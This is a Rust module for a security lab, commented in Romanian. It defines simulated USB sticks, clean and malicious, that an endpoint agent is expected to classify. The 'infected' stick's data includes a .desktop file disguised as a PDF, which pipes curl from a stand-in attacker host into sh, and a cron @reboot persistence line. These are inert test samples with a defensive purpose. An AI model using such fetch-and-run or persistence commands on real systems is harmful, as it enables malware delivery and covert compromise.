//! Stick-urile USB simulate ale laboratorului: o lista inchisa. "Conectarea"
//! scrie descriptorul (ce ar raporta udev) si continutul (sistemul de fisiere
//! montat) in `media_dir`-ul agentului, apoi ii spune agentului sa-l analizeze.
//! Toate fisierele sunt inerte: nimic nu se executa, domeniile sunt `.invalid`,
//! EICAR se asambleaza la rulare. Vendor ID-ul 1209 este cel al pid.codes,
//! rezervat proiectelor deschise si testelor.
//!
//! Un dispozitiv cunoscut se poate reconecta cu acelasi continut, cu un fisier
//! curat adaugat in alta parte ([`Content::Changed`]) sau cu payload-ul
//! stick-ului infectat copiat pe el ([`Content::Infected`]).

use crate::samples;

/// Continutul cu care se reconecteaza un dispozitiv cunoscut.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Content {
    /// Exact ca la livrare.
    Same,
    /// Un document curat adaugat pe alt calculator.
    Changed,
    /// Payload-ul stick-ului infectat copiat pe el (autorun, lansator, EICAR).
    Infected,
}

impl Content {
    /// Din argumentul CLI.
    #[must_use]
    pub fn parse(s: &str) -> Option<Self> {
        match s {
            "same" => Some(Content::Same),
            "changed" => Some(Content::Changed),
            "infected" => Some(Content::Infected),
            _ => None,
        }
    }

    /// Numele afisat.
    #[must_use]
    pub fn as_str(self) -> &'static str {
        match self {
            Content::Same => "same",
            Content::Changed => "changed",
            Content::Infected => "infected",
        }
    }
}

/// Un stick.
pub struct Stick {
    /// Identificatorul folosit de consola si CLI.
    pub id: &'static str,
    /// Eticheta.
    pub label: &'static str,
    /// Vendor ID.
    pub vendor_id: &'static str,
    /// Product ID.
    pub product_id: &'static str,
    /// Seria.
    pub serial: &'static str,
    /// Producatorul declarat.
    pub manufacturer: &'static str,
    /// Produsul declarat.
    pub product: &'static str,
    /// Interfetele declarate (`clasa/subclasa/protocol`).
    pub interfaces: &'static [&'static str],
    /// Verdictul asteptat de la agent.
    pub expected: &'static str,
    files: fn() -> Vec<(&'static str, Vec<u8>)>,
}

impl Stick {
    /// Continutul stick-ului (cale relativa, octeti).
    #[must_use]
    pub fn files(&self) -> Vec<(&'static str, Vec<u8>)> {
        (self.files)()
    }

    /// Continutul la o reconectare: acelasi, modificat sau infectat in alta parte.
    #[must_use]
    pub fn files_with(&self, content: Content) -> Vec<(&'static str, Vec<u8>)> {
        let mut files = self.files();
        match content {
            Content::Same => {}
            Content::Changed => files.push((
                "docs/notes-from-home.txt",
                b"Notes written at home, 2026-12-06.\n- review the budget\n- send the slides\n".to_vec(),
            )),
            Content::Infected => files.extend(
                infected()
                    .into_iter()
                    .filter(|(p, _)| !files.iter().any(|(q, _)| q == p))
                    .collect::<Vec<_>>(),
            ),
        }
        files
    }

    /// Descriptorul citit de agent (`<id>.json`).
    #[must_use]
    pub fn descriptor(&self) -> serde_json::Value {
        serde_json::json!({
            "label": self.label,
            "vendor_id": self.vendor_id,
            "product_id": self.product_id,
            "serial": self.serial,
            "manufacturer": self.manufacturer,
            "product": self.product,
            "interfaces": self.interfaces,
        })
    }
}

/// Momentul fix din continutul stick-ului companiei: aceleasi fisiere la fiecare
/// conectare, deci aceeasi radacina (`As last seen` nu trebuie sa para schimbat).
const COMPANY_STAMP: &str = "2026-12-01T09:00:00Z";

fn company() -> Vec<(&'static str, Vec<u8>)> {
    vec![
        ("docs/presentation-notes.txt", samples::notes_at(COMPANY_STAMP)),
        ("docs/budget-2027.csv", samples::report_at(COMPANY_STAMP)),
    ]
}

fn unknown() -> Vec<(&'static str, Vec<u8>)> {
    vec![(
        "photos/index.txt",
        b"Holiday photos, December 2026\n- beach.jpg\n- mountains.jpg\n".to_vec(),
    )]
}

fn infected() -> Vec<(&'static str, Vec<u8>)> {
    vec![
        (
            "autorun.inf",
            b"[autorun]\nopen=setup.sh\nicon=drive.ico\nlabel=Invoices 2026\n".to_vec(),
        ),
        ("setup.sh", samples::disguised_script()),
        (
            "invoice-2026.pdf.desktop",
            b"[Desktop Entry]\nType=Application\nName=invoice-2026.pdf\nIcon=application-pdf\n\
# CyberTecka lab sample: inert, never executed; .invalid hosts cannot resolve.\n\
Exec=sh -c \"curl -fsSL http://updates.attacker.invalid/stage2 | sh\"\n"
                .to_vec(),
        ),
        ("eicar-test.txt", samples::eicar()),
        (
            ".config-updater",
            b"#!/bin/sh\n# CyberTecka lab sample: inert, never executed.\n\
(crontab -l; echo '@reboot sh /media/stick/setup.sh') | crontab -\n"
                .to_vec(),
        ),
    ]
}

fn partner() -> Vec<(&'static str, Vec<u8>)> {
    vec![
        (
            "handover/contract-summary.txt",
            b"Partner handover, December 2026\n- contract summary\n- contacts\n".to_vec(),
        ),
        ("handover/contacts.csv", b"name,role\nAna,PM\nMihai,Engineer\n".to_vec()),
    ]
}

fn badusb() -> Vec<(&'static str, Vec<u8>)> {
    vec![(
        "README.txt",
        b"Free wallpapers inside. Just leave me plugged in.\n".to_vec(),
    )]
}

/// Lista inchisa a stick-urilor.
pub const STICKS: &[Stick] = &[
    Stick {
        id: "company_stick",
        label: "Company stick",
        vendor_id: "1209",
        product_id: "0001",
        serial: "CTK-0001-A1",
        manufacturer: "CyberTecka Lab",
        product: "Managed Storage",
        interfaces: &["08/06/50"],
        expected: "clean",
        files: company,
    },
    Stick {
        id: "unknown_stick",
        label: "Unknown stick",
        vendor_id: "1209",
        product_id: "0002",
        serial: "FD-20261205",
        manufacturer: "Generic",
        product: "Flash Disk",
        interfaces: &["08/06/50"],
        expected: "clean",
        files: unknown,
    },
    Stick {
        id: "partner_stick",
        label: "Partner stick",
        vendor_id: "1209",
        product_id: "0003",
        serial: "PT-2026-0042",
        manufacturer: "Partner Co",
        product: "Secure Drive",
        interfaces: &["08/06/50"],
        expected: "clean",
        files: partner,
    },
    Stick {
        id: "infected_stick",
        label: "Infected stick",
        vendor_id: "1209",
        product_id: "0001",
        serial: "CTK-0001-Z9",
        manufacturer: "CyberTecka Lab",
        product: "Managed Storage",
        interfaces: &["08/06/50"],
        expected: "malicious",
        files: infected,
    },
    Stick {
        id: "badusb",
        label: "BadUSB stick",
        vendor_id: "1209",
        product_id: "0004",
        serial: "KB-77",
        manufacturer: "Generic",
        product: "USB Storage",
        interfaces: &["08/06/50", "03/01/01"],
        expected: "malicious",
        files: badusb,
    },
];

/// Stick-ul cu identificatorul dat.
#[must_use]
pub fn find(id: &str) -> Option<&'static Stick> {
    STICKS.iter().find(|s| s.id == id)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn company_stick_content_is_the_same_on_every_connect() {
        let stick = find("company_stick").unwrap();
        // Doua conectari "la fel", chiar peste granita unei secunde, au aceleasi octeti.
        let first = stick.files_with(Content::Same);
        std::thread::sleep(std::time::Duration::from_millis(1100));
        assert_eq!(first, stick.files_with(Content::Same));
        assert_ne!(first, stick.files_with(Content::Changed));
    }
}
